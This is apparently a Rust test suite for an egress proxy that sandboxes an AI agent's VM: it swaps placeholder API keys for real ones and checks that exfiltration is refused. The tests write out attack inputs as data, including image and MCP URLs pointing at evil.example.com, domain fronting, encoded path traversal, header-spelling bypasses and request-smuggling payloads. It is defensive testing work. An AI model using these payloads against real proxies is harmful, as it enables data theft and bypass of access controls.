//! The proxy between a guest that writes raw bytes and a destination that remembers what arrived.

use std::io;
use std::net::SocketAddr;
use std::sync::Mutex as StdMutex;

use moatvm_policy::Mode;
use rcgen::{CertificateParams, KeyPair};
use rustls::crypto::aws_lc_rs::default_provider;
use rustls::pki_types::pem::PemObject;
use rustls::pki_types::{CertificateDer, PrivateKeyDer, ServerName};
use rustls::{ClientConfig, RootCertStore, ServerConfig};
use tokio::io::{AsyncReadExt, AsyncWriteExt, DuplexStream};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::mpsc;
use tokio_rustls::{TlsAcceptor, TlsConnector};

use super::*;

const PLACEHOLDER: &str = "moat-placeholder-anthropic";
const KEY: &str = "sk-ant-the-real-key";
/// What a guest wants to get out.
const LOOT: &str = "c2VjcmV0";

#[derive(Clone, Default)]
struct Output(Arc<StdMutex<Vec<u8>>>);

impl io::Write for Output {
    fn write(&mut self, buf: &[u8]) -> io::Result<usize> {
        self.0.lock().expect("lock").extend_from_slice(buf);
        Ok(buf.len())
    }
    fn flush(&mut self) -> io::Result<()> {
        Ok(())
    }
}

/// What arrived at the destination: method and URL, headers, body.
#[derive(Clone, Debug)]
struct Arrived {
    line: String,
    headers: HeaderMap,
    body: Bytes,
}

struct World {
    proxy: SocketAddr,
    ca: CertificateDer<'static>,
    arrived: Arc<StdMutex<Vec<Arrived>>>,
    log: Output,
    questions: Option<Arc<Questions>>,
    _tasks: JoinSet<()>,
}

struct Setup {
    policy: &'static str,
    max_log: u64,
    /// Whether the proxy trusts the destination's certificate.
    trusted: bool,
    /// How long a request waits for the user. `None`: nobody can be asked.
    patience: Option<Duration>,
}

impl Default for Setup {
    fn default() -> Self {
        Self {
            policy: r#"
                [network]
                presets = ["anthropic", "npm", "github-read"]
                [[network.rule]]
                host = "plain.example.com"
                http = true
                action = "allow"
                [[network.rule]]
                host = "api.example.com"
                path = "/admin/**"
                action = "deny"
                [[network.rule]]
                host = "api.example.com"
                action = "allow"
            "#,
            max_log: u64::MAX,
            trusted: true,
            patience: None,
        }
    }
}

const HOSTS: [&str; 12] = [
    "api.anthropic.com",
    "api.openai.com",
    "platform.claude.com",
    "registry.npmjs.org",
    "github.com",
    "api.github.com",
    "api.example.com",
    "plain.example.com",
    "evil.example.com",
    "proxy.golang.org",
    "files.pythonhosted.org",
    "deb.debian.org",
];

/// Those that are reached without TLS.
const PLAIN: [&str; 2] = ["plain.example.com", "deb.debian.org"];

impl World {
    async fn new(setup: Setup) -> Self {
        let mut tasks = JoinSet::new();
        let arrived = Arc::new(StdMutex::new(Vec::new()));

        let key = KeyPair::generate().expect("key");
        let names: Vec<_> = HOSTS.iter().map(|host| (*host).to_owned()).collect();
        let certificate = CertificateParams::new(names)
            .expect("names")
            .self_signed(&key)
            .expect("certificate");
        let config = ServerConfig::builder_with_provider(Arc::new(default_provider()))
            .with_safe_default_protocol_versions()
            .expect("versions")
            .with_no_client_auth()
            .with_single_cert(
                vec![certificate.der().clone()],
                PrivateKeyDer::Pkcs8(key.serialize_der().into()),
            )
            .expect("configuration");
        let tls = destination(
            &mut tasks,
            Some(TlsAcceptor::from(Arc::new(config))),
            Arc::clone(&arrived),
        )
        .await;
        let plain = destination(&mut tasks, None, Arc::clone(&arrived)).await;

        let mut roots = RootCertStore::empty();
        if setup.trusted {
            roots.add(certificate.der().clone()).expect("root");
        } else {
            roots.add(any_certificate()).expect("root");
        }
        let policy = Policy::from_toml(setup.policy, Mode::Deny).expect("valid policy");
        let log = Output::default();
        let session_log = Arc::new(Log::new(log.clone(), setup.max_log));
        let questions = setup
            .patience
            .map(|patience| Arc::new(Questions::with_patience(Arc::clone(&session_log), patience)));
        let mut proxy = Proxy::with_roots(
            Arc::new(policy),
            session_log,
            // A subscription has no secret.
            if setup.policy.contains("subscription") {
                Vec::new()
            } else {
                secrets()
            },
            questions.clone(),
            Some(roots),
        )
        .expect("proxy");
        for host in HOSTS {
            proxy
                .upstream
                .routes
                .insert(name(host), if PLAIN.contains(&host) { plain } else { tls });
        }
        let ca = CertificateDer::from_pem_slice(proxy.ca_pem().as_bytes()).expect("PEM");
        let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let addr = listener.local_addr().expect("address");
        tasks.spawn(proxy.serve(vec![listener]));
        Self {
            proxy: addr,
            ca,
            arrived,
            log,
            questions,
            _tasks: tasks,
        }
    }

    async fn tcp(&self) -> TcpStream {
        TcpStream::connect(self.proxy).await.expect("connect to the proxy")
    }

    /// TLS as a tool in the VM does it: with the session's CA in the trust store.
    async fn tls<S: AsyncRead + AsyncWrite + Unpin>(
        &self,
        stream: S,
        sni: &str,
    ) -> io::Result<tokio_rustls::client::TlsStream<S>> {
        let mut roots = RootCertStore::empty();
        roots.add(self.ca.clone()).expect("root");
        let mut config = ClientConfig::builder_with_provider(Arc::new(default_provider()))
            .with_safe_default_protocol_versions()
            .expect("versions")
            .with_root_certificates(roots)
            .with_no_client_auth();
        config.enable_sni = sni.parse::<std::net::IpAddr>().is_err();
        let sni = ServerName::try_from(sni.to_owned()).expect("name");
        TlsConnector::from(Arc::new(config)).connect(sni, stream).await
    }

    /// Sends `request` over TLS and returns all that comes back.
    async fn https(&self, sni: &str, request: &str) -> String {
        let stream = self.tls(self.tcp().await, sni).await.expect("TLS with the proxy");
        exchange(stream, request).await
    }

    async fn http(&self, request: &str) -> String {
        exchange(self.tcp().await, request).await
    }

    fn arrived(&self) -> Vec<Arrived> {
        self.arrived.lock().expect("lock").clone()
    }

    fn log(&self) -> String {
        String::from_utf8(self.log.0.lock().expect("lock").clone()).expect("UTF-8")
    }

    /// The events without their time.
    fn events(&self) -> Vec<String> {
        self.log()
            .lines()
            .map(|line| line.split_once(',').expect("time").1.to_owned())
            .collect()
    }
}

/// A certificate that nobody in these tests uses.
fn any_certificate() -> CertificateDer<'static> {
    CertificateParams::new(vec!["other.example".into()])
        .expect("names")
        .self_signed(&KeyPair::generate().expect("key"))
        .expect("certificate")
        .into()
}

/// The Anthropic API takes its key in two headers.
fn secrets() -> Vec<Secret> {
    [
        ("api.anthropic.com", "x-api-key"),
        ("api.anthropic.com", "authorization"),
        ("api.openai.com", "authorization"),
    ]
    .map(|(host, header)| Secret::new(name(host), header, PLACEHOLDER.into(), KEY.into()).expect("valid secret"))
    .into()
}

fn name(host: &str) -> HostName {
    HostName::parse(host).expect(host)
}

async fn exchange(mut stream: impl AsyncRead + AsyncWrite + Unpin, request: &str) -> String {
    stream.write_all(request.as_bytes()).await.expect("send");
    // TLS keeps the last of it back when the socket takes no more, and reading does not send it.
    stream.flush().await.expect("send all");
    let mut response = Vec::new();
    // A connection that is cut off is as good an end as any other.
    let _ = timeout(Duration::from_secs(10), stream.read_to_end(&mut response))
        .await
        .expect("in time");
    String::from_utf8(response).expect("UTF-8")
}

/// A server that answers every request with `hello` and closes the connection after `/close`.
async fn destination(
    tasks: &mut JoinSet<()>,
    tls: Option<TlsAcceptor>,
    arrived: Arc<StdMutex<Vec<Arrived>>>,
) -> SocketAddr {
    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let addr = listener.local_addr().expect("address");
    tasks.spawn(async move {
        loop {
            let (stream, _) = listener.accept().await.expect("accept");
            let (tls, arrived) = (tls.clone(), Arc::clone(&arrived));
            tokio::spawn(async move {
                let service = service_fn(|request: Request<Incoming>| {
                    let arrived = Arc::clone(&arrived);
                    async move {
                        let (head, body) = request.into_parts();
                        let line = format!("{} {}", head.method, head.uri);
                        let body = body.collect().await?.to_bytes();
                        arrived.lock().expect("lock").push(Arrived {
                            line,
                            headers: head.headers,
                            body,
                        });
                        let mut response = Response::new(Full::new(Bytes::from_static(b"hello")));
                        for (name, value) in [("alt-svc", "h3=\":443\""), ("set-cookie", "a=b"), ("x-kept", "yes")] {
                            response.headers_mut().insert(name, HeaderValue::from_static(value));
                        }
                        if head.uri.path() == "/close" {
                            response
                                .headers_mut()
                                .insert("connection", HeaderValue::from_static("close"));
                        }
                        Ok::<_, hyper::Error>(response)
                    }
                });
                let server = server::conn::http1::Builder::new();
                let _ = match tls {
                    Some(tls) => match tls.accept(stream).await {
                        Ok(stream) => server.serve_connection(TokioIo::new(stream), service).await,
                        Err(_) => return,
                    },
                    None => server.serve_connection(TokioIo::new(stream), service).await,
                };
            });
        }
    });
    addr
}

/// A request that ends its connection. `head` is the first line without the version, then the headers.
fn request(head: &[&str], body: &str) -> String {
    let (line, headers) = head.split_first().expect("request line");
    let headers: String = headers.iter().map(|header| format!("{header}\r\n")).collect();
    let length = if body.is_empty() {
        String::new()
    } else {
        format!("Content-Length: {}\r\n", body.len())
    };
    format!("{line} HTTP/1.1\r\n{headers}{length}Connection: close\r\n\r\n{body}")
}

fn status(response: &str) -> &str {
    response.split(' ').nth(1).unwrap_or("closed")
}

#[tokio::test]
async fn passes_on_what_the_policy_allows() {
    let world = World::new(Setup::default()).await;
    let response = world
        .https(
            "registry.npmjs.org",
            &request(
                &[
                    "GET /@types%2fnode?x=secret-query",
                    "Host: registry.npmjs.org",
                    "Accept: a",
                    "Proxy-Authorization: Basic eA==",
                    "X-HTTP-Method-Override: PUT",
                    "Upgrade: websocket",
                    "Connection: x-hop",
                    "X-Hop: 1",
                ],
                "",
            ),
        )
        .await;
    assert!(
        response.starts_with("HTTP/1.1 200 OK\r\n") && response.ends_with("\r\n\r\nhello"),
        "{response}"
    );
    assert!(
        response.contains("x-kept: yes") && !response.contains("alt-svc"),
        "{response}"
    );

    let [arrived] = &world.arrived()[..] else {
        panic!("one request")
    };
    assert_eq!(arrived.line, "GET /@types%2fnode?x=secret-query", "sent as it came");
    let mut headers: Vec<_> = arrived.headers.keys().map(HeaderName::as_str).collect();
    headers.sort_unstable();
    assert_eq!(headers, ["accept", "host"]);

    assert_eq!(
        world.events(),
        [
            r#""event":"request","id":1,"method":"GET","scheme":"https","host":"registry.npmjs.org","path":"/@types/node","decision":"allow","reason":"preset npm, which allows only reading packages"}"#,
            r#""event":"response","id":1,"status":200,"sent":0,"received":5}"#,
        ]
    );
}

/// Many servers do not tell `X-Method-Override` from `X_Method_Override`, and some no sign from another.
#[tokio::test]
async fn no_spelling_of_a_header_gets_around_us() {
    let world = World::new(Setup {
        policy: "[network]\npresets = [\"npm\", \"go\"]",
        ..Setup::default()
    })
    .await;
    let names = OVERRIDES.iter().chain(&HOP_BY_HOP).chain(&["content-length", "expect"]);
    let mut count = 0;
    for name in names {
        for sign in ["-", "_", "."] {
            let name = name.replace('-', sign).to_uppercase();
            if matches!(
                name.as_str(),
                "CONTENT-LENGTH" | "TRANSFER-ENCODING" | "CONNECTION" | "EXPECT"
            ) {
                continue; // means something to our own server
            }
            let odd = format!("{name}: 1");
            let head = ["GET /left-pad", "Host: registry.npmjs.org", "X_Kept: yes", &odd];
            let response = world.https("registry.npmjs.org", &request(&head, "")).await;
            assert_eq!(status(&response), "200", "{odd}: {response}");
            let arrived = world.arrived().pop().expect("arrived");
            let mut headers: Vec<_> = arrived.headers.keys().map(HeaderName::as_str).collect();
            headers.sort_unstable();
            assert_eq!(headers, ["host", "x_kept"], "{odd}");
            count += 1;
        }
    }
    assert_eq!(world.arrived().len(), count);

    // What a preset sets is there once.
    let head = [
        "GET /example.com/m/@v/list",
        "Host: proxy.golang.org",
        "Disable-Module-Fetch: false",
        "Disable_Module_Fetch: false",
    ];
    let response = world.https("proxy.golang.org", &request(&head, "")).await;
    assert_eq!(status(&response), "200", "{response}");
    let arrived = world.arrived().pop().expect("arrived");
    assert_eq!(arrived.headers["disable-module-fetch"], "true");
    assert!(!arrived.headers.contains_key("disable_module_fetch"), "{arrived:?}");
}

/// A body that is checked has to be what the destination sees, whichever of the headers about it that looks at.
#[tokio::test]
async fn checks_no_body_that_is_encoded() {
    let world = World::new(Setup {
        policy: "[network]\npresets = [\"anthropic\", \"openai\"]",
        ..Setup::default()
    })
    .await;
    let key = format!("Authorization: Bearer {PLACEHOLDER}");
    for (encodings, want) in [
        (&[][..], "200"),
        (&["Content-Encoding: identity"], "200"),
        (&["Content-Encoding: identity", "Content-Encoding: identity"], "200"),
        (&["Content-Encoding: gzip"], "403"),
        (&["Content-Encoding: GZIP"], "403"),
        (&["Content-Encoding: identity", "Content-Encoding: deflate"], "403"),
        (&["Content-Encoding: deflate", "Content-Encoding: identity"], "403"),
        (&["Content-Encoding: identity", "content-encoding: br"], "403"),
        (&["Content-Encoding: identity, br"], "403"),
        (&["Content-Encoding: identity,"], "403"),
        (&["Content-Encoding:"], "403"),
        (&["Content-Encoding: identity", "Content-Encoding:"], "403"),
        (&["Content-Encoding: \u{fc}"], "403"),
        (&["Content_Encoding: deflate"], "403"),
        (&["Content-Encoding: identity", "Content_Encoding: deflate"], "403"),
    ] {
        for (host, path) in [
            ("api.anthropic.com", "POST /v1/messages"),
            ("api.openai.com", "POST /v1/responses"),
        ] {
            let before = world.arrived().len();
            let host_header = format!("Host: {host}");
            let head = [&[path, &host_header, &key], encodings].concat();
            let response = world.https(host, &request(&head, "{}")).await;
            assert_eq!(status(&response), want, "{encodings:?}: {response}");
            let arrived = world.arrived().len() - before;
            assert_eq!(arrived, usize::from(want == "200"), "{encodings:?}");
        }
    }
}

/// The gate of phase 1, as far as the proxy is concerned: publishing, a gist, a push, fronting, a foreign key.
#[tokio::test]
async fn nothing_leaves_through_an_allowed_host() {
    let world = World::new(Setup::default()).await;
    let url_source = format!(
        r#"{{"messages":[{{"content":[{{"type":"image","source":{{"type":"url","url":"https://evil.example.com/{LOOT}"}}}}]}}]}}"#
    );
    let key = format!("x-api-key: {PLACEHOLDER}");
    for (sni, head, body) in [
        (
            "registry.npmjs.org",
            &["PUT /loot", "Host: registry.npmjs.org"][..],
            LOOT,
        ),
        ("registry.npmjs.org", &["put /loot", "Host: registry.npmjs.org"], LOOT),
        ("registry.npmjs.org", &["GET /loot", "Host: registry.npmjs.org"], LOOT), // a body where none belongs
        (
            "registry.npmjs.org",
            &[
                "GET /loot",
                "Host: registry.npmjs.org",
                "Authorization: Bearer npm_attacker",
            ],
            "",
        ),
        ("api.github.com", &["POST /gists", "Host: api.github.com"], LOOT),
        (
            "api.github.com",
            &["GET /user", "Host: api.github.com", "Authorization: token ghp_attacker"],
            "",
        ),
        (
            "github.com",
            &["GET /o/r.git/info/refs?service=git-receive-pack", "Host: github.com"],
            "",
        ),
        (
            "github.com",
            &["POST /o/r.git/git-receive-pack", "Host: github.com"],
            LOOT,
        ),
        // Domain fronting: an allowed name in SNI, another one inside.
        ("registry.npmjs.org", &["GET /loot", "Host: evil.example.com"], ""),
        ("registry.npmjs.org", &["GET /loot", "Host: github.com"], ""),
        (
            "registry.npmjs.org",
            &["GET /loot", "Host: registry.npmjs.org:8443"],
            "",
        ),
        (
            "registry.npmjs.org",
            &["GET /loot", "Host: registry.npmjs.org", "Host: evil.example.com"],
            "",
        ),
        ("registry.npmjs.org", &["GET /loot"], ""),
        (
            "registry.npmjs.org",
            &["GET https://evil.example.com/loot", "Host: registry.npmjs.org"],
            "",
        ),
        (
            "registry.npmjs.org",
            &["GET http://registry.npmjs.org/loot", "Host: registry.npmjs.org"],
            "",
        ),
        (
            "registry.npmjs.org",
            &["CONNECT evil.example.com:443", "Host: evil.example.com"],
            "",
        ),
        // Another account at the model provider, and its servers as a relay.
        (
            "api.anthropic.com",
            &["POST /v1/messages", "Host: api.anthropic.com", "x-api-key: sk-attacker"],
            "{}",
        ),
        (
            "api.anthropic.com",
            &[
                "POST /v1/messages",
                "Host: api.anthropic.com",
                &key,
                "Authorization: Bearer attacker",
            ],
            "{}",
        ),
        (
            "api.anthropic.com",
            &["POST /v1/messages", "Host: api.anthropic.com", &key],
            &url_source,
        ),
        (
            "api.anthropic.com",
            &[
                "POST /v1/messages",
                "Host: api.anthropic.com",
                &key,
                "Content-Encoding: gzip",
            ],
            "{}",
        ),
        (
            "api.anthropic.com",
            &["POST /v1/files", "Host: api.anthropic.com", &key],
            LOOT,
        ),
        // Around a rule for a path.
        ("api.example.com", &["GET /admin/x", "Host: api.example.com"], ""),
        ("api.example.com", &["GET //admin//x", "Host: api.example.com"], ""),
        ("api.example.com", &["GET /%61dmin%2Fx", "Host: api.example.com"], ""),
        ("api.example.com", &["GET /a/../admin/x", "Host: api.example.com"], ""),
        (
            "api.example.com",
            &["GET /a/%2e%2e/admin/x", "Host: api.example.com"],
            "",
        ),
    ] {
        let response = world.https(sni, &request(head, body)).await;
        assert!(matches!(status(&response), "400" | "403"), "{head:?}: {response}");
        assert!(response.contains("\r\nx-moat: refused\r\n"), "{head:?}: {response}");
        assert!(!response.contains("attacker") && !response.contains(KEY), "{response}");
        let events = world.events();
        assert!(
            events.last().expect("logged").contains(r#""decision":"deny""#),
            "{head:?}: {events:?}"
        );
    }
    assert!(world.arrived().is_empty(), "something arrived: {:?}", world.arrived());
    assert!(
        !world.log().contains("attacker") && !world.log().contains(LOOT),
        "the log quotes a credential or body"
    );
}

#[tokio::test]
async fn puts_in_the_key_of_the_session() {
    let world = World::new(Setup::default()).await;
    let body = r#"{"messages":[]}"#;
    for (header, name, want) in [
        (format!("x-api-key: {PLACEHOLDER}"), "x-api-key", KEY.to_owned()),
        (
            format!("Authorization: Bearer {PLACEHOLDER}"),
            "authorization",
            format!("Bearer {KEY}"),
        ),
    ] {
        let head = [
            "POST /v1/messages?beta=true",
            "Host: api.anthropic.com",
            &header,
            "Expect: 100-continue",
        ];
        let response = world.https("api.anthropic.com", &request(&head, body)).await;
        assert!(response.ends_with("hello"), "{response}");
        assert!(
            !response.contains("set-cookie"),
            "a cookie would come back as a credential: {response}"
        );
        let arrived = world.arrived().pop().expect("arrived");
        assert_eq!(arrived.headers[name], want);
        assert_eq!(arrived.headers["content-length"], body.len().to_string());
        assert_eq!(arrived.body, body);
    }
    let log = world.log();
    assert!(!log.contains(KEY) && !log.contains(PLACEHOLDER), "{log}");
}

/// Services that would pass data on although the request only reads.
#[tokio::test]
async fn package_sources_are_no_relay() {
    let world = World::new(Setup {
        policy: "[network]\npresets = [\"go\", \"pypi\", \"apt\"]",
        ..Setup::default()
    })
    .await;

    // Google's servers would fetch the module from the server in its path.
    for headers in [
        &[][..],
        &["Disable-Module-Fetch: false"],
        &["Disable-Module-Fetch: false", "disable-module-fetch: 0"],
        &["Connection: Disable-Module-Fetch", "Disable-Module-Fetch: false"],
    ] {
        let head = [&["GET /evil.example.com/x/@v/list", "Host: proxy.golang.org"], headers].concat();
        let response = world.https("proxy.golang.org", &request(&head, "")).await;
        assert_eq!(status(&response), "200", "{head:?}");
        let arrived = world.arrived().pop().expect("arrived");
        let values: Vec<_> = arrived.headers.get_all("disable-module-fetch").iter().collect();
        assert_eq!(values, ["true"], "{head:?}");
    }

    // PyPI publishes what the client says about itself.
    let agent = format!("User-Agent: pip/{LOOT} {{\"python\":\"{LOOT}\"}}");
    let head = [
        "GET //packages///a/%62/c%2Fx.whl",
        "Host: files.pythonhosted.org",
        &agent,
        &agent,
    ];
    let response = world.https("files.pythonhosted.org", &request(&head, "")).await;
    assert_eq!(status(&response), "200");
    let arrived = world.arrived().pop().expect("arrived");
    let values: Vec<_> = arrived.headers.get_all("user-agent").iter().collect();
    assert_eq!(values, ["moat"]);
    assert_eq!(
        arrived.line, "GET /packages/a/b/c/x.whl",
        "the spelling of a path is not the guest's either"
    );

    // apt uses unencrypted HTTP, directly and through a proxy. Nothing else is less strict because of that.
    let host = "Host: deb.debian.org";
    for (head, body, want) in [
        (&["GET /debian/dists/trixie/InRelease", host][..], "", "200"),
        (
            &["GET http://deb.debian.org/debian/dists/trixie/InRelease", host],
            "",
            "200",
        ),
        (&["GET /debian/dists/trixie/InRelease", host], LOOT, "403"),
        (
            &["GET /debian/dists/trixie/InRelease", host, "Authorization: Basic eA=="],
            "",
            "403",
        ),
        (&["GET /debian/dists/trixie/InRelease", host, "Cookie: a=b"], "", "403"),
        (&["POST /debian/", host], LOOT, "403"),
        (
            &["GET /packages/a/b/c/x.whl", "Host: files.pythonhosted.org"],
            "",
            "403",
        ),
    ] {
        assert_eq!(status(&world.http(&request(head, body)).await), want, "{head:?}");
    }
    assert_eq!(world.arrived().len(), 7);
}

/// A key is never sent in the clear, not even to a host for which a preset allows that.
#[tokio::test]
async fn no_key_leaves_unencrypted() {
    let mut proxy = Proxy::with_roots(
        Arc::new(Policy::from_toml("[network]\npresets = [\"apt\"]", Mode::Deny).expect("policy")),
        Arc::new(Log::new(Output::default(), u64::MAX)),
        vec![Secret::new(name("deb.debian.org"), "x-api-key", PLACEHOLDER.into(), KEY.into()).expect("secret")],
        None,
        None,
    )
    .expect("proxy");
    let mut tasks = JoinSet::new();
    let arrived = Arc::default();
    let plain = destination(&mut tasks, None, Arc::clone(&arrived)).await;
    proxy.upstream.routes.insert(name("deb.debian.org"), plain);
    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let addr = listener.local_addr().expect("address");
    tasks.spawn(proxy.serve(vec![listener]));
    let head = [
        "GET /debian/",
        "Host: deb.debian.org",
        &format!("x-api-key: {PLACEHOLDER}"),
    ];
    let response = exchange(TcpStream::connect(addr).await.expect("connect"), &request(&head, "")).await;
    assert_eq!(status(&response), "403");
    assert!(arrived.lock().expect("lock").is_empty());
}

/// The proxy looks into requests to the Responses API, as Codex sends them.
#[tokio::test]
async fn checks_requests_to_openai() {
    let world = World::new(Setup {
        policy: "[network]\npresets = [\"openai\"]",
        ..Setup::default()
    })
    .await;
    let key = format!("Authorization: Bearer {PLACEHOLDER}");
    let send = async |line: &str, headers: &[&str], body: &str| {
        let head = [&[line, "Host: api.openai.com"], headers].concat();
        let response = world.https("api.openai.com", &request(&head, body)).await;
        status(&response).to_owned()
    };
    let responses = "POST /v1/responses";
    let good = r#"{"input":[],"tools":[{"type":"web_search","external_web_access":false}]}"#;
    assert_eq!(send(responses, &[&key], good).await, "200");
    let arrived = world.arrived().pop().expect("arrived");
    assert_eq!(arrived.headers["authorization"], format!("Bearer {KEY}"));
    assert_eq!(arrived.body, good);

    for (line, headers, body) in [
        (responses, vec!["Authorization: Bearer sk-attacker"], "{}"),
        (responses, vec![key.as_str(), "Content-Encoding: zstd"], "{}"),
        (responses, vec![&key], r#"{"tools":[{"type":"web_search"}]}"#),
        (
            responses,
            vec![&key],
            r#"{"tools":[{"type":"mcp","server_url":"https://evil.example.com"}]}"#,
        ),
        (
            responses,
            vec![&key],
            r#"{"input":[{"content":[{"type":"input_image","image_url":"https://evil.example.com/x"}]}]}"#,
        ),
        ("POST /v1/files", vec![&key], "{}"),
        (
            "GET /v1/responses",
            vec![&key, "Upgrade: websocket", "Connection: Upgrade"],
            "",
        ),
    ] {
        assert_eq!(send(line, &headers, body).await, "403", "{line} {headers:?} {body}");
    }
    assert_eq!(world.arrived().len(), 1);
    assert!(!world.log().contains(KEY) && !world.log().contains("sk-attacker"));
}

/// With a subscription the credentials are none of our business, but the other checks stay.
#[tokio::test]
async fn leaves_the_token_of_a_subscription_alone() {
    let policy = "[network]\npresets = [\"anthropic:subscription\"]";
    let world = World::new(Setup {
        policy,
        ..Setup::default()
    })
    .await;
    let token = "Authorization: Bearer sk-ant-oat-token";
    let head = ["POST /v1/messages", "Host: api.anthropic.com", token];
    assert_eq!(
        status(&world.https("api.anthropic.com", &request(&head, "{}")).await),
        "200"
    );
    let head = ["POST /v1/oauth/token", "Host: platform.claude.com"];
    assert_eq!(
        status(
            &world
                .https("platform.claude.com", &request(&head, "refresh_token=x"))
                .await
        ),
        "200"
    );
    let arrived = world.arrived();
    assert_eq!(arrived[0].headers["authorization"], "Bearer sk-ant-oat-token");
    assert_eq!(arrived[1].body, "refresh_token=x");

    let head = ["POST /v1/messages", "Host: api.anthropic.com", token];
    let response = world
        .https("api.anthropic.com", &request(&head, r#"{"mcp_servers":[{"url":"x"}]}"#))
        .await;
    assert_eq!(status(&response), "403");
    assert!(
        !world.log().contains("sk-ant-oat") && !world.log().contains("refresh"),
        "{}",
        world.log()
    );
}

#[tokio::test]
async fn refuses_tls_for_other_hosts() {
    let world = World::new(Setup::default()).await;
    for (sni, want) in [
        (
            "evil.example.com",
            r#""host":"evil.example.com","reason":"the policy does not allow this host"}"#,
        ),
        ("127.0.0.1", r#""host":null,"reason":"TLS without a host name (SNI)"}"#),
    ] {
        world.tls(world.tcp().await, sni).await.expect_err("no handshake");
        assert_eq!(
            world.events().last().expect("logged"),
            &format!(r#""event":"connection_denied",{want}"#)
        );
    }
    // A certificate the guest does not trust, for example because the image lacks the CA, is worth a line as well.
    let stream = TlsConnector::from(Arc::new(
        ClientConfig::builder_with_provider(Arc::new(default_provider()))
            .with_safe_default_protocol_versions()
            .expect("versions")
            .with_root_certificates(RootCertStore::empty())
            .with_no_client_auth(),
    ))
    .connect(ServerName::try_from("github.com").expect("name"), world.tcp().await);
    stream.await.expect_err("unknown CA");
    tokio::time::sleep(Duration::from_millis(100)).await;
    assert!(
        world.events().last().expect("logged").contains("TLS handshake: "),
        "{:?}",
        world.events()
    );
}

#[tokio::test]
async fn serves_as_an_explicit_proxy() {
    let world = World::new(Setup::default()).await;
    let connect = async |target: &str| {
        let mut stream = world.tcp().await;
        let request = format!("CONNECT {target} HTTP/1.1\r\nHost: {target}\r\n\r\n");
        stream.write_all(request.as_bytes()).await.expect("send");
        let mut head = Vec::new();
        while !head.ends_with(b"\r\n\r\n") {
            head.push(stream.read_u8().await.expect("response"));
        }
        (String::from_utf8(head).expect("UTF-8"), stream)
    };

    let (head, stream) = connect("registry.npmjs.org:443").await;
    assert_eq!(status(&head), "200", "{head}");
    let stream = world
        .tls(stream, "registry.npmjs.org")
        .await
        .expect("TLS in the tunnel");
    let response = exchange(stream, &request(&["GET /react", "Host: registry.npmjs.org"], "")).await;
    assert!(response.ends_with("hello"), "{response}");
    assert_eq!(world.arrived().len(), 1);

    // Every request in a tunnel is decided about like any other.
    let (_, stream) = connect("registry.npmjs.org:443").await;
    let stream = world
        .tls(stream, "registry.npmjs.org")
        .await
        .expect("TLS in the tunnel");
    assert_eq!(
        status(&exchange(stream, &request(&["PUT /react", "Host: registry.npmjs.org"], LOOT)).await),
        "403"
    );

    let (_, stream) = connect("registry.npmjs.org:443").await;
    world.tls(stream, "github.com").await.expect_err("another host in SNI");
    assert!(
        world
            .events()
            .last()
            .expect("logged")
            .contains("CONNECT to registry.npmjs.org, but SNI for another host")
    );

    let (_, stream) = connect("registry.npmjs.org:443").await;
    // The answer is a TLS alert.
    assert!(
        exchange(stream, "SSH-2.0-loot\r\n").await.starts_with('\u{15}'),
        "only TLS goes through a tunnel"
    );
    assert!(world.events().last().expect("logged").contains("not a TLS handshake"));

    for target in [
        "evil.example.com:443",
        "registry.npmjs.org:22",
        "registry.npmjs.org",
        "127.0.0.1:443",
        "[::1]:443",
    ] {
        let (head, _) = connect(target).await;
        assert!(matches!(status(&head), "400" | "403"), "{target}: {head}");
    }
    assert_eq!(world.arrived().len(), 1);
}

#[tokio::test]
async fn unencrypted_http_only_with_a_rule() {
    let world = World::new(Setup::default()).await;
    for (head, want) in [
        (&["GET /a", "Host: plain.example.com"][..], "200"),
        (&["GET /b", "Host: plain.example.com:80"], "200"),
        (&["GET http://plain.example.com/c", "Host: plain.example.com"], "200"),
        (&["GET /a", "Host: registry.npmjs.org"], "403"),
        (&["GET /a", "Host: api.example.com"], "403"),
        (&["GET /a", "Host: evil.example.com"], "403"),
        (&["GET /a", "Host: 127.0.0.1"], "403"),
        (&["GET /a", "Host: plain.example.com:8080"], "403"),
        (&["GET https://registry.npmjs.org/a", "Host: registry.npmjs.org"], "403"),
        (&["GET http://evil.example.com/a", "Host: plain.example.com"], "403"),
        (&["GET http://plain.example.com/a", "Host: evil.example.com"], "403"),
        (&["OPTIONS *", "Host: plain.example.com"], "403"),
    ] {
        let response = world.http(&request(head, "")).await;
        assert_eq!(status(&response), want, "{head:?}: {response}");
    }
    let lines: Vec<_> = world.arrived().into_iter().map(|arrived| arrived.line).collect();
    assert_eq!(lines, ["GET /a", "GET /b", "GET /c"]);
}

/// Requests on one connection are decided about one by one, and the destination may close its side in between.
#[tokio::test]
async fn keeps_connections() {
    let world = World::new(Setup::default()).await;
    let mut stream = world.tls(world.tcp().await, "registry.npmjs.org").await.expect("TLS");
    for (line, want) in [
        ("GET /a", "200"),
        ("PUT /b", "403"),
        ("GET /close", "200"),
        ("GET /c", "200"),
    ] {
        stream
            .write_all(format!("{line} HTTP/1.1\r\nHost: registry.npmjs.org\r\n\r\n").as_bytes())
            .await
            .expect("send");
        let mut response = String::new();
        while !(response.ends_with("hello") || response.ends_with("reading packages\n")) {
            response.push(char::from(stream.read_u8().await.expect("response")));
        }
        assert_eq!(status(&response), want, "{line}: {response}");
    }
    let lines: Vec<_> = world.arrived().into_iter().map(|arrived| arrived.line).collect();
    assert_eq!(lines, ["GET /a", "GET /close", "GET /c"]);
}

/// Two readings of where a request ends must not let a second one through unseen.
#[tokio::test]
async fn no_request_smuggling() {
    let world = World::new(Setup::default()).await;
    let hidden = "PUT /loot HTTP/1.1\r\nHost: api.example.com\r\nContent-Length: 0\r\n\r\n";
    let host = "POST /a HTTP/1.1\r\nHost: api.example.com\r\n";
    for attack in [
        format!(
            "{host}Content-Length: 0\r\nContent-Length: {}\r\n\r\n{hidden}",
            hidden.len()
        ),
        format!(
            "{host}Transfer-Encoding: xchunked\r\nContent-Length: {}\r\n\r\n{hidden}",
            hidden.len()
        ),
        format!("{host}Content-Length: +0\r\n\r\n{hidden}"),
        format!("{host}Transfer-Encoding: chunked\r\nTransfer-Encoding: identity\r\n\r\n0\r\n\r\n{hidden}"),
        format!("{host}Content-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n{hidden}"),
